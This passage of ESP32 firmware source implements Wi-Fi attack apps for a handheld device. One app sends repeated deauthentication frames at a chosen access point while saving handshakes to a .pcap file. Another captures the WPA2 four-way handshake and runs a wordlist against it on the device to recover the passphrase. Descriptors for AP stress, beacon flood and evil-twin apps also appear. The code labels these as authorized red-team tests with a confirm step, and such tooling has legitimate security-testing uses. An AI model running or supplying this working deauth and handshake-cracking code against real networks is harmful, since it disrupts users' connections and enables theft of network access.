            "by sending deauths so its clients reconnect. Only for a network you own or are authorized to test.\n\n"
            "Press to START.\nBackspace to cancel.",
            dcTarget.ssid, dcTarget.channel);
    } else {
        lv_label_set_text_fmt(dcDetail,
            "%s\n\n#" HEX_DIM " FILE#\n%s\n\n"
            "#" HEX_DIM " BEACONS# %u\n#" HEX_DIM " EAPOL# %u  %s\n#" HEX_DIM " DEAUTHS# %u\n\n"
            "Press or S to stop.",
            dcEapol >= 4 ? "#" HEX_GREEN " LIKELY FULL HANDSHAKE#" : "#" HEX_RED " CAPTURING + DEAUTHING#",
            dcFile ? dcName : "(no SD - not saving)",
            (unsigned)dcBeacons, (unsigned)dcEapol, dcEapol >= 4 ? "OK" : "", (unsigned)dcDeauthSent);
    }
}

void dcBuildUi()
{
    dcScr = themeNewScreen();
    themeAddBgLeft(dcScr);

    dcHead = lv_label_create(dcScr);
    lv_label_set_recolor(dcHead, true);
    lv_obj_set_style_text_font(dcHead, &lv_font_montserrat_20, 0);
    lv_obj_align(dcHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(dcScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(dcScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    dcInfo = lv_label_create(dcScr);
    lv_label_set_recolor(dcInfo, true);
    lv_obj_set_style_text_font(dcInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(dcInfo, COL_W);
    lv_obj_align(dcInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    themeRowList(dcScr, 5, 76, COL_W - 8, 30, 26, DC_ROWS, dcRowBox, dcRowBar, dcRowText);

    dcHint = lv_label_create(dcScr);
    lv_obj_set_style_text_font(dcHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(dcHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(dcHint, "WHEEL PICK   PRESS SELECT   BACK STOP");
    lv_obj_align(dcHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(dcScr);

    lv_obj_t *panel = lv_obj_create(dcScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    dcDetail = lv_label_create(panel);
    lv_label_set_recolor(dcDetail, true);
    lv_obj_set_style_text_font(dcDetail, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(dcDetail, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(dcDetail, MAP_W - 20);
}

static void dcEnter()
{
    dcPhase = DC_PICK;
    dcApCount = 0;
    dcSel = 0;
    dcTop = 0;
    dcBeacons = 0;
    dcEapol = 0;
    dcDeauthSent = 0;
    lv_screen_load(dcScr);
    dcUpdateUi();
}

static void dcLeave()
{
    if (dcPhase == DC_RUN) dcStopRun();
    if (dcScanning) { WiFi.scanDelete(); dcScanning = false; }
    dcPhase = DC_PICK;
}

static bool dcBack()
{
    if (dcPhase == DC_RUN)     { dcStopRun(); dcPhase = DC_PICK; dcUpdateUi(); return true; }
    if (dcPhase == DC_CONFIRM) { dcPhase = DC_PICK; dcUpdateUi(); return true; }
    return false;
}

static void dcLoop(char c, int wheel, bool press)
{
    if (dcPhase == DC_PICK) {
        if (wheel && dcApCount > 0) {
            dcSel = ((dcSel + wheel) % dcApCount + dcApCount) % dcApCount;
            if (dcSel < dcTop) dcTop = dcSel;
            if (dcSel >= dcTop + DC_ROWS) dcTop = dcSel - DC_ROWS + 1;
        }
        if (press && dcApCount > 0 && dcSel < dcApCount) {
            dcTarget = dcAps[dcSel];
            dcPhase = DC_CONFIRM;
        }
        if (!isWifiScanningActive()) {
            WiFi.scanNetworks(true, true, true, PASSIVE_MS_PER_CH);
            dcScanning = true;
        }
    } else if (dcPhase == DC_CONFIRM) {
        if (press) { dcStartRun(); dcPhase = DC_RUN; }
    } else {   // DC_RUN
        if (press || c == 's' || c == 'S') { dcStopRun(); dcPhase = DC_PICK; }
        else {
            PmkCapEvent ev;
            int drained = 0;
            while (drained < 32 && pmkPoll(ev)) {
                if (ev.isBeacon) dcBeacons++; else if (!ev.isSae) dcEapol++;
                if (dcFile) {
                    uint8_t h[PCAP_RECORD_LEN];
                    uint32_t ms = millis();
                    pcapRecordHeader(h, ms / 1000, (ms % 1000) * 1000, ev.len, ev.len);
                    dcFile.write(h, PCAP_RECORD_LEN);
                    dcFile.write(ev.raw, ev.len);
                }
                drained++;
            }
            uint32_t now = millis();
            if (now - dcLastDeauth >= 800) {          // a light, periodic nudge, not a constant flood
                dcLastDeauth = now;
                for (int i = 0; i < 4; i++) if (waSendDeauth(dcTarget.bssid, dcTarget.channel, 7)) dcDeauthSent++;
            }
            static uint32_t lastFlush = 0;
            if (dcFile && now - lastFlush > 1000) { lastFlush = now; dcFile.flush(); }
        }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 300) { lastUi = millis(); dcUpdateUi(); }
}

// ---------- PW Test app (red team) ----------
// Captures a WPA2 handshake from an AP you pick (deauthing so a client reconnects), then tries a
// wordlist against it ON DEVICE to see if the passphrase is weak. The ESP32 is far too slow to be a
// real cracker, so this is a quick "is my password obviously weak / common" check against a short
// list - the thorough test is still hcxpcapngtool + hashcat on a PC. Wordlist: /loot/wordlist.txt
// (one 8-63 char passphrase per line) if present, else a small built-in list of common passwords.
// All the key math is in wpa_crack.h (host-tested). TRANSMITS; a CONFIRM step gates it. Own networks only.

enum PtPhase { PT_PICK, PT_CONFIRM, PT_CATCH, PT_TEST, PT_DONE };
static const int PT_ROWS = 4;
static const int PT_MAX  = 24;
struct PtAp { uint8_t bssid[6]; char ssid[33]; uint8_t channel; int8_t rssi; };
static PtAp       ptAps[PT_MAX];
static int        ptApCount = 0, ptSel = 0, ptTop = 0;
static bool       ptScanning = false;
static PtPhase    ptPhase = PT_PICK;
static PtAp       ptTarget;
static bool       ptHaveM1 = false, ptHaveM2 = false, ptBadVer = false;
static uint8_t    ptAnonce[32], ptSnonce[32], ptSa[6];
static uint8_t    ptM2[256];
static uint16_t   ptM2Len = 0;
static uint8_t    ptMic[16];
static uint32_t   ptLastDeauth = 0, ptDeauthSent = 0;
static File       ptWl;
static bool       ptWlOpen = false;
static int        ptBuiltinI = 0;
static uint32_t   ptTested = 0, ptTestStartMs = 0;
static char       ptFound[64];
static bool       ptFoundOk = false;
static lv_obj_t  *ptScr, *ptHead, *ptInfo, *ptHint;
static lv_obj_t  *ptRowBox[PT_ROWS], *ptRowBar[PT_ROWS], *ptRowText[PT_ROWS];
static lv_obj_t  *ptDetail;

static const char *PT_BUILTIN[] = {
    "password", "12345678", "123456789", "1234567890", "password1", "qwerty123", "11111111", "abcdefgh",
    "iloveyou", "sunshine", "football", "baseball", "welcome1", "admin123", "00000000", "passw0rd",
    "superman", "trustno1", "dragon12", "letmein1"
};
static const int PT_BUILTIN_N = (int)(sizeof(PT_BUILTIN) / sizeof(PT_BUILTIN[0]));

static bool ptNextPassword(char *out, size_t cap)
{
    if (ptWlOpen) {
        while (ptWl.available()) {
            String line = ptWl.readStringUntil('\n');
            line.trim();
            if (line.length() >= 8 && line.length() <= 63) { snprintf(out, cap, "%s", line.c_str()); return true; }
        }
        return false;
    }
    if (ptBuiltinI < PT_BUILTIN_N) { snprintf(out, cap, "%s", PT_BUILTIN[ptBuiltinI++]); return true; }
    return false;
}

static void ptHandleScanResult()
{
    int n = WiFi.scanComplete();
    if (n == WIFI_SCAN_RUNNING) return;
    ptScanning = false;
    ptApCount = 0;
    for (int i = 0; i < n && ptApCount < PT_MAX; i++) {
        String s = WiFi.SSID(i);
        if (!s.length()) continue;                 // need the SSID to derive the PMK
        uint8_t *b = WiFi.BSSID(i);
        if (!b) continue;
        PtAp &a = ptAps[ptApCount++];
        memcpy(a.bssid, b, 6);
        snprintf(a.ssid, sizeof(a.ssid), "%s", uiSafe(s).c_str());
        a.channel = WiFi.channel(i);
        a.rssi = WiFi.RSSI(i);
    }
    WiFi.scanDelete();
    if (ptSel >= ptApCount) ptSel = ptApCount ? ptApCount - 1 : 0;
}

static void ptHandleEapol(const PmkCapEvent &ev)
{
    EapolKey k = eapolParse(ev.raw, ev.len);
    if (!k.valid || !k.pairwise) return;
    if (k.ack && !k.mic) {                          // message 1 (AP -> STA): ANonce
        memcpy(ptAnonce, k.nonce, 32);
        ptHaveM1 = true;
    } else if (k.mic && !k.ack) {                   // message 2 (STA -> AP): SNonce + MIC
        if (k.version != 2) { ptBadVer = true; return; }
        if (k.eapolLen > sizeof(ptM2)) return;
        memcpy(ptSnonce, k.nonce, 32);
        memcpy(ptSa, k.a2, 6);
        memcpy(ptM2, ev.raw + k.eapolOffset, k.eapolLen);
        memcpy(ptMic, k.keyMic, 16);
        memset(ptM2 + 81, 0, 16);                   // zero the MIC field for the HMAC input
        ptM2Len = k.eapolLen;
        ptHaveM2 = true;
    }
}

static void ptStartCatch()
{
    ptHaveM1 = ptHaveM2 = ptBadVer = false;
    ptLastDeauth = 0;
    ptDeauthSent = 0;
    pmkStartCapture(ptTarget.bssid, ptTarget.channel);
}

static void ptStartTest()
{
    pmkStopCapture();
    ptWlOpen = false;
    ptBuiltinI = 0;
    if (sdOk && SD.exists("/loot/wordlist.txt")) { ptWl = SD.open("/loot/wordlist.txt", FILE_READ); ptWlOpen = (bool)ptWl; }
    ptTested = 0;
    ptFoundOk = false;
    ptFound[0] = 0;
    ptTestStartMs = millis();
}

static void ptCleanup()
{
    if (ptPhase == PT_CATCH) pmkStopCapture();
    if (ptWlOpen) { ptWl.close(); ptWlOpen = false; }
}

static void ptRefreshList()
{
    for (int r = 0; r < PT_ROWS; r++) {
        int idx = ptTop + r;
        bool show = ptPhase == PT_PICK && idx < ptApCount;
        if (show) {
            const PtAp &a = ptAps[idx];
            lv_label_set_text_fmt(ptRowText[r], "#" HEX_CYAN " %2u# %s", a.channel, a.ssid);
            lv_obj_set_style_border_opa(ptRowBox[r], LV_OPA_TRANSP, 0);
        } else {
            lv_label_set_text(ptRowText[r], (ptPhase == PT_PICK && ptApCount == 0 && r == 0) ? "SCANNING..." : "");
            lv_obj_set_style_border_opa(ptRowBox[r], (ptPhase == PT_PICK && ptApCount == 0 && r == 0) ? LV_OPA_30 : LV_OPA_TRANSP, 0);
        }
        bool sel = show && idx == ptSel;
        lv_obj_set_style_bg_opa(ptRowBox[r], sel ? LV_OPA_40 : LV_OPA_TRANSP, 0);
        lv_obj_set_style_bg_opa(ptRowBar[r], sel ? LV_OPA_COVER : LV_OPA_TRANSP, 0);
    }
}

static void ptUpdateUi()
{
    if (ptPhase == PT_PICK)         lv_label_set_text(ptHead, "#" HEX_CYAN " PICK TARGET#");
    else if (ptPhase == PT_CONFIRM) lv_label_set_text(ptHead, "#" HEX_YEL " CONFIRM#");
    else if (ptPhase == PT_CATCH)   lv_label_set_text(ptHead, "#" HEX_RED " CATCHING#");
    else if (ptPhase == PT_TEST)    lv_label_set_text(ptHead, "#" HEX_YEL " TESTING#");
    else                            lv_label_set_text(ptHead, ptFoundOk ? "#" HEX_RED " WEAK#" : "#" HEX_GREEN " NOT FOUND#");

    if (ptPhase == PT_PICK)
        lv_label_set_text_fmt(ptInfo, "#" HEX_DIM " APS# %u   %s", (unsigned)ptApCount, ptScanning ? "SCANNING" : "");
    else {
        uint32_t secs = (millis() - ptTestStartMs) / 1000;
        unsigned rate = (ptPhase >= PT_TEST && secs) ? (unsigned)(ptTested / secs) : 0;
        lv_label_set_text_fmt(ptInfo, "#" HEX_DIM " SSID# %s\n#" HEX_DIM " TRIED# %u   #" HEX_DIM " %s# %u",
            ptTarget.ssid, (unsigned)ptTested, ptPhase == PT_CATCH ? "DEAUTH" : "P/S", ptPhase == PT_CATCH ? (unsigned)ptDeauthSent : rate);
    }

    ptRefreshList();

    if (ptPhase == PT_PICK) {
        if (ptApCount > 0 && ptSel < ptApCount) {
            const PtAp &a = ptAps[ptSel];
            lv_label_set_text_fmt(ptDetail,
                "#" HEX_CYAN " TARGET#\n\n#" HEX_DIM " SSID#\n%s\n\n#" HEX_DIM " CH# %u   #" HEX_DIM " RSSI# %d\n\n"
                "Press to pick, then it captures the handshake and tries a wordlist on-device.",
                a.ssid, a.channel, a.rssi);
        } else {
            lv_label_set_text(ptDetail, "#" HEX_DIM " SCANNING#\n\nScroll to your own AP and press to pick it.");
        }
    } else if (ptPhase == PT_CONFIRM) {
        lv_label_set_text_fmt(ptDetail,
            "#" HEX_RED " THIS TRANSMITS#\n\n"
            "Captures the handshake of #" HEX_YEL " %s# (deauthing so a client reconnects), then tries a wordlist on-device.\n\n"
            "Slow - meant for a short list of weak/common passwords, not real cracking. Own networks only.\n\n"
            "Press to START.\nBackspace to cancel.",
            ptTarget.ssid);
    } else if (ptPhase == PT_CATCH) {
        lv_label_set_text_fmt(ptDetail,
            "#" HEX_RED " CAPTURING HANDSHAKE#\n\n"
            "#" HEX_DIM " MSG 1 (ANonce)# %s\n#" HEX_DIM " MSG 2 (SNonce+MIC)# %s\n\n"
            "Sending deauths so a client reconnects. Reconnect a device to the AP to speed this up.%s\n\n"
            "Press or S to cancel.",
            ptHaveM1 ? "OK" : "...", ptHaveM2 ? "OK" : "...",
            ptBadVer ? "\n\n#" HEX_YEL " (saw a non-WPA2 handshake this app can't test)#" : "");
    } else if (ptPhase == PT_TEST) {
        lv_label_set_text_fmt(ptDetail,
            "#" HEX_YEL " TESTING PASSWORDS#\n\n"
            "Source: %s\n\n#" HEX_DIM " TRIED# %u\n\n"
            "Press or S to stop.",
            ptWlOpen ? "/loot/wordlist.txt" : "built-in common list",
            (unsigned)ptTested);
    } else {   // PT_DONE
        if (ptFoundOk)
            lv_label_set_text_fmt(ptDetail,
                "#" HEX_RED " WEAK PASSWORD#\n\nThe passphrase for\n#" HEX_YEL " %s#\nis:\n\n#" HEX_RED " %s#\n\n"
                "It was in the list - change it. Press to run again.",
                ptTarget.ssid, ptFound);
        else
            lv_label_set_text_fmt(ptDetail,
                "#" HEX_GREEN " NOT IN THE LIST#\n\nTried %u passwords against #" HEX_YEL " %s# with no match.\n\n"
                "That only means it isn't one of those - not that it's strong. Use hashcat on a PC for a real test.\n\n"
                "Press to run again.",
                (unsigned)ptTested, ptTarget.ssid);
    }
}

void ptBuildUi()
{
    ptScr = themeNewScreen();
    themeAddBgLeft(ptScr);

    ptHead = lv_label_create(ptScr);
    lv_label_set_recolor(ptHead, true);
    lv_obj_set_style_text_font(ptHead, &lv_font_montserrat_20, 0);
    lv_obj_align(ptHead, LV_ALIGN_TOP_LEFT, 5, 4);
    themeBar(ptScr, 5, 31, 120, 2, C_CYAN, LV_OPA_COVER);
    themeBar(ptScr, 125, 31, 120, 1, C_MAG, LV_OPA_50);

    ptInfo = lv_label_create(ptScr);
    lv_label_set_recolor(ptInfo, true);
    lv_obj_set_style_text_font(ptInfo, &lv_font_montserrat_14, 0);
    lv_obj_set_width(ptInfo, COL_W);
    lv_obj_align(ptInfo, LV_ALIGN_TOP_LEFT, 5, 38);

    themeRowList(ptScr, 5, 76, COL_W - 8, 30, 26, PT_ROWS, ptRowBox, ptRowBar, ptRowText);

    ptHint = lv_label_create(ptScr);
    lv_obj_set_style_text_font(ptHint, &lv_font_montserrat_12, 0);
    lv_obj_set_style_text_color(ptHint, lv_color_hex(C_DIM), 0);
    lv_label_set_text(ptHint, "WHEEL PICK   PRESS SELECT   BACK STOP");
    lv_obj_align(ptHint, LV_ALIGN_BOTTOM_LEFT, 5, -5);

    themeDivider(ptScr);

    lv_obj_t *panel = lv_obj_create(ptScr);
    lv_obj_remove_style_all(panel);
    lv_obj_set_size(panel, MAP_W, MAP_H);
    lv_obj_set_pos(panel, MAP_X, 0);
    lv_obj_set_style_bg_color(panel, lv_color_hex(C_PANEL), 0);
    lv_obj_set_style_bg_opa(panel, LV_OPA_COVER, 0);
    lv_obj_set_style_pad_all(panel, 10, 0);

    ptDetail = lv_label_create(panel);
    lv_label_set_recolor(ptDetail, true);
    lv_obj_set_style_text_font(ptDetail, &lv_font_montserrat_14, 0);
    lv_label_set_long_mode(ptDetail, LV_LABEL_LONG_MODE_WRAP);
    lv_obj_set_width(ptDetail, MAP_W - 20);
}

static void ptEnter()
{
    ptPhase = PT_PICK;
    ptApCount = 0;
    ptSel = 0;
    ptTop = 0;
    ptTested = 0;
    ptFoundOk = false;
    lv_screen_load(ptScr);
    ptUpdateUi();
}

static void ptLeave()
{
    ptCleanup();
    ptPhase = PT_PICK;
    if (ptScanning) { WiFi.scanDelete(); ptScanning = false; }
}

static bool ptBack()
{
    if (ptPhase == PT_PICK) return false;
    ptCleanup();
    ptPhase = PT_PICK;
    ptUpdateUi();
    return true;
}

static void ptLoop(char c, int wheel, bool press)
{
    bool stop = press || c == 's' || c == 'S';

    if (ptPhase == PT_PICK) {
        if (wheel && ptApCount > 0) {
            ptSel = ((ptSel + wheel) % ptApCount + ptApCount) % ptApCount;
            if (ptSel < ptTop) ptTop = ptSel;
            if (ptSel >= ptTop + PT_ROWS) ptTop = ptSel - PT_ROWS + 1;
        }
        if (press && ptApCount > 0 && ptSel < ptApCount) { ptTarget = ptAps[ptSel]; ptPhase = PT_CONFIRM; }
        if (!isWifiScanningActive()) {
            WiFi.scanNetworks(true, true, true, PASSIVE_MS_PER_CH);
            ptScanning = true;
        }
    } else if (ptPhase == PT_CONFIRM) {
        if (press) { ptStartCatch(); ptPhase = PT_CATCH; }
    } else if (ptPhase == PT_CATCH) {
        if (stop) { pmkStopCapture(); ptPhase = PT_PICK; }
        else {
            PmkCapEvent ev;
            int drained = 0;
            while (drained < 32 && pmkPoll(ev)) { if (!ev.isBeacon && !ev.isSae) ptHandleEapol(ev); drained++; }
            uint32_t now = millis();
            if (now - ptLastDeauth >= 800) {
                ptLastDeauth = now;
                for (int i = 0; i < 4; i++) if (waSendDeauth(ptTarget.bssid, ptTarget.channel, 7)) ptDeauthSent++;
            }
            if (ptHaveM1 && ptHaveM2) { ptStartTest(); ptPhase = PT_TEST; }
        }
    } else if (ptPhase == PT_TEST) {
        if (stop) { ptCleanup(); ptPhase = PT_PICK; }
        else {
            char pw[64];
            if (!ptNextPassword(pw, sizeof(pw))) { if (ptWlOpen) { ptWl.close(); ptWlOpen = false; } ptPhase = PT_DONE; }
            else {
                ptTested++;
                if (wcWpaTest(pw, ptTarget.ssid, ptTarget.bssid, ptSa, ptAnonce, ptSnonce, ptM2, ptM2Len, ptMic)) {
                    snprintf(ptFound, sizeof(ptFound), "%s", pw);
                    ptFoundOk = true;
                    if (ptWlOpen) { ptWl.close(); ptWlOpen = false; }
                    ptPhase = PT_DONE;
                }
            }
        }
    } else {   // PT_DONE
        if (press) { ptEnter(); return; }
    }

    static uint32_t lastUi = 0;
    if (millis() - lastUi > 300) { lastUi = millis(); ptUpdateUi(); }
}


// ---- scan accessors so main's loop() can finish a target-picker scan after leaving the app ----
bool asIsScanning() { return asScanning; }
void asPollScan()   { asHandleScanResult(); }
bool etIsScanning() { return etScanning; }
void etPollScan()   { etHandleScanResult(); }
bool dcIsScanning() { return dcScanning; }
void dcPollScan()   { dcHandleScanResult(); }
bool ptIsScanning() { return ptScanning; }
void ptPollScan()   { ptHandleScanResult(); }

const App appApStress = {
    "AP STRESS", "DEAUTH RESILIENCE TEST",
    "Sends broadcast deauth frames at one AP you pick, to test how its clients cope with and recover from a deauth attack. TRANSMITS - a CONFIRM step gates it. For a network you own or are authorized to test.",
    asEnter, asLeave, asLoop, asBack
};
const App appBeaconFlood = {
    "BEACON FLOOD", "FAKE-AP STRESS TEST",
    "Broadcasts a crowd of fake access points across channels 1-11 to stress scanners and clients. TRANSMITS - a CONFIRM step gates it. For your own authorized testing.",
    bfEnter, bfLeave, bfLoop, bfBack
};
const App appEvilTwin = {
    "EVIL TWIN", "CLONE AP + PORTAL",
    "Stands up an open AP cloning an SSID you pick, with a captive portal (a plain authorized-test notice, no sign-in), to test whether your devices auto-join and a portal can reach them. TRANSMITS - a CONFIRM gates it.",
    etEnter, etLeave, etLoop, etBack
};
const App appDeauthCap = {
    "DEAUTH CAP", "DEAUTH + HANDSHAKE CAPTURE",
    "Picks an AP, captures its beacons and EAPOL to an SD .pcap, and sends periodic deauths so clients reconnect and their WPA 4-way handshake is caught. For hcxpcapngtool + hashcat. TRANSMITS - a CONFIRM gates it. Own / authorized networks only.",
    dcEnter, dcLeave, dcLoop, dcBack
};
const App appPwTest = {
    "PW TEST", "WEAK-PASSWORD QUICK-CHECK",
    "Captures a handshake from an AP you pick, then tries a wordlist (/loot/wordlist.txt or a built-in common list) against it ON DEVICE to flag a weak passphrase. Slow - a quick check, not a real cracker; use hashcat on a PC for that. TRANSMITS - a CONFIRM gates it. Own networks only.",
    ptEnter, ptLeave, ptLoop, ptBack
};
